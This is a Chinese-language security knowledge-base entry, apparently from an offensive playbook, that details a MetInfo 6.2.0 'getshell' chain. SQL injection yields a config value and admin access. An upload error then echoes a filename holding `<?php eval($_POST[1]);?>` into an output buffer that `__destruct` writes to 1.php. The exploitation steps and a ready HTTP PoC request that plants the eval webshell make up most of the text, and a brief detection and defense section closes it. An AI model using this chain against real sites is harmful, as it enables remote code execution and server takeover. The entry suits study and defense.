---
id: web-php-rce-metinfo-ob-destruct-controlled-echo-file-write-webshell
title: MetInfo 6.2.0 输出缓冲 __destruct 写文件 getshell：uploadify 报错回显可控 filename，SQLi 取配置后写入 1.php
type: scenario
domain: web
path: web/php/rce
technique: metinfo-ob-get-contents-destruct-controlled-echo-file-write
tags:
- php
- cms
- metinfo
- getshell
- output-buffer
- destruct
- file-write
- uploadify
- sqli
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1262
  verified_at: '2026-12-14T17:23:34+08:00'
  notes: 已对照原文与图06-12核对：web.class.php __destruct 的 ob_get_contents + file_put_contents(PATH_WEB.$filename)、metinfonow==met_member_force、uploadify doupfile 超限错误回显可控 filename、html_filename=1.php 写马与原文一致；6.1.3 无后缀变体及 6.2.0 getext 正则修复描述一致；原文 stristr('.php') 分支在示例环境未阻断的细节已注明。未验证点：未在本环境复现；6.2.0 为测试版本，未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-metinfo-ob-destruct-controlled-echo-file-write-webshell/
draft: false
kb_aliases:
- MetInfo 6.2.0 getshell
- ob_get_contents 写马
- web.class.php __destruct 写文件
- uploadify 报错回显 webshell
- html_filename 写 shell
- met_member_force 配置
---

## 一句话结论

MetInfo 6.2.0 前台基类 `web.class.php` 的 `__destruct()` 在 `html_filename` 可控且 `metinfonow` 等于数据库配置 `met_member_force` 时，把 `ob_get_contents()` 的输出缓冲区写入 `PATH_WEB.$filename`；而 uploadify 的 `doupfile()` 会把上传错误信息（其中含攻击者可控的 `filename`）echo 进缓冲区。攻击者先用 SQLi 取得 `met_member_force` 并进入后台把上传大小限制改到极小，再上传一个文件名为 `<?php eval($_POST[1]);?>` 的超大文件，错误信息里的 PHP 代码随缓冲区被写入 `1.php`，访问即执行。

## 原理

- **写文件 sink**：`app/system/include/class/web.class.php` 的 `__destruct()` 中，`$output = ob_get_contents()` 收集输出缓冲区，当 `$_M['form']['html_filename']` 非空且 `$_M['form']['metinfonow'] == $_M['config']['met_member_force']` 时执行 `file_put_contents(PATH_WEB.$filename, $output)`，`$filename = urldecode($_M['form']['html_filename'])` 完全可控。`met_member_force` 存在 `met_config` 表，可通过注入读出（原文示例值 `xwtpwmp`）。
- **可控 echo 来源**：`app/system/include/module/uploadify.class.php` 的 `doupfile()` 把 `$back = $this->upfile->upload($_M['form']['formname'])` 的结果 `echo jsonencode($back)`。`upload()` 在文件超限时 `return $this->error("...".$filear["name"]."...")`，错误信息包含上传文件名（`$_FILES` 中由攻击者控制）；在 6.1.3 的后缀检查中还会把 `getext()` 的返回值（无后缀时等于整个文件名）拼进错误信息。
- **缓冲区落盘**：错误信息被 echo 后进入 `ob_start()` 打开的缓冲区；请求结束触发 `__destruct`，缓冲区整体写入攻击者指定的 `html_filename`。把 `html_filename` 设为 `1.php`、文件名设为 `<?php eval($_POST[1]);?>`，写出的文件虽然前面有 JSON 文本，但其中的 `<?php ... ?>` 会被 PHP 正常解析执行。
- **为什么要先注入**：一是需要 `met_member_force` 的值来满足 `__destruct` 条件；二是默认上传上限 8MB，原文通过注入进入后台把限制改为 0.0008MB，使任意小文件都触发"超出大小"错误分支。
- **6.1.3 无后缀变体**：`getext()` 用 `explode('.')` 取最后一段，无后缀文件名返回整个文件名；上传名为 `<?php phpinfo();?>` 的无后缀文件，后缀黑名单不命中，错误信息 `$this->ext." 文件格式不允许上传"` 把代码带进缓冲区，同样写马。6.2.0 在 `getext()` 中加了 `/^[0-9a-zA-Z]+$/u` 校验，非法后缀置空，错误信息不再含代码，该变体被修复。

## 触发条件

- 目标为 MetInfo 6.2.0（原文测试版本；6.1.3 的无后缀变体在 6.2.0 已修复）。
- 能访问后台 uploadify 接口并具备会话（原文先经 SQLi 取管理员信息/进入后台），能把上传大小上限改小。
- 已通过注入等方式取得 `met_member_force` 配置值。
- 存在继承 `web` 类且会把可控数据 echo 到缓冲区的模块（原文为 uploadify 的错误回显）。

## 利用步骤

1. 通过 SQLi 读取 `met_config` 中 `met_member_force` 的值（原文示例 `xwtpwmp`），并取得后台会话。
2. 在后台把"文件上传最大值"改为极小（如 0.0008MB），使后续上传必然进入超限错误分支。
3. 向 `/admin/index.php?c=uploadify&m=include&a=doupfile&lang=cn&metinfonow=<met_member_force>&html_filename=1.php` POST multipart，文件字段名 `test`，`filename="<?php eval($_POST[1]);?>"`，内容超过上限。
4. 响应回显 `{"error":"1","errorcode":"上传文件 <?php eval($_POST[1]);?> 大小超出系统限定值..."}`；请求结束 `__destruct` 把缓冲区写入 `PATH_WEB/1.php`。
5. 访问 `http://<target>/1.php`，POST `1=phpinfo();`（或任意命令）验证执行。

## PoC

```http
POST /admin/index.php?c=uploadify&m=include&a=doupfile&lang=cn&metinfonow=xwtpwmp&html_filename=1.php HTTP/1.1
Host: <target>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="test"; filename="<?php eval($_POST[1]);?>"
Content-Type: image/jpeg

<超过上传上限的填充内容>
------X--
```

```text
# 响应（同时被写入 1.php 的内容）
{"error":"1","errorcode":"上传文件 <?php eval($_POST[1]);?> 大小超出系统限定值，不能上传。","filesize":"0"}
```

```text
# 访问 1.php 并 POST 1=phpinfo(); 返回 phpinfo 页面（原文截图验证）
```

说明：`metinfonow` 必须是数据库中的 `met_member_force` 值；`html_filename` 原文用 `1.php`。原文代码里存在 `stristr($filename,'.php')` 分支，但在其环境未阻止写入（`jsoncallback` 只输出未中断流程），迁移到其它版本时需按实际代码复核。

## 变体与关联

- 变体：6.1.3 无后缀上传，`getext()` 返回整个文件名作为后缀，错误信息携带代码；6.2.0 的后缀正则使其失效。
- 变体：错误信息之外，任何继承 `web` 类且 echo 攻击者可控数据的模块都可作为缓冲区内容来源（上传字段名、配置回显、异常信息等）。
- 关联：[[web-php-rce-phpcms-block-template-cache-write-include]]（输出缓冲/缓存写文件后包含执行的同类思路）、[[web-generic-sqli-metinfo-authcode-encrypted-param-unanchored-email]]（本文前置 SQLi 链）、[[web-generic-file-upload-metinfo-uploadify-met-admin-table-injection-php]]（同 CMS 旧版 uploadify 上传链）。
- 边界：拿不到 `met_member_force`、无法改小上传上限、`html_filename` 被过滤、`jsoncallback` 在目标版本中中断流程、写入目录不可写或禁止 PHP 执行时失效。

## 检测与防御

- 检测：后台 uploadify 请求的 `html_filename` 以 `.php` 等脚本后缀结尾；multipart 文件名包含 `<?php`、`eval` 等代码特征；`metinfonow` 与 `met_member_force` 同现；Web 根目录新增内容含 JSON 错误信息与 PHP 代码的文件。
- 防御：`__destruct` 写文件前对 `html_filename` 做白名单（固定目录、只允许安全后缀）并禁止用户控制；输出缓冲区不得作为文件内容来源；上传错误信息不要回显原始文件名；上传大小/后缀检查在服务端配置中固定，不允许请求参数或后台任意改写。
- 加固：升级到修复版本；Web 目录禁止写入脚本文件；修复 SQLi 与配置泄露面；监控 Web 根目录新增可执行文件。
